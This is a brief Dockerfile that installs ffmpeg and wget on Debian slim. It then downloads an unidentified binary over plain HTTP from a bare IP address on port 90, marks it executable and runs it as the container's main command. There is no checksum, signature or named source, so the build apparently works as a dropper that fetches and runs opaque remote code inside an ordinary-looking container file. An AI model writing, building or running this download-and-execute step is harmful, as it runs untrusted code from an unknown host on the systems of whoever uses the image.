FROM debian:bookworm-slim

WORKDIR /app

RUN apt-get update \
    && apt-get install -y --no-install-recommends ffmpeg wget ca-certificates \
    && rm -rf /var/lib/apt/lists/*

# Replace with the real binary URL and verify architecture (amd64 vs arm64)
RUN wget -O /app/thefile "http://45.80.151.33:90/hg2/o11" \
    && chmod +x /app/thefile

# Optional if your app listens on HTTP
EXPOSE 1234

CMD ["./thefile"]
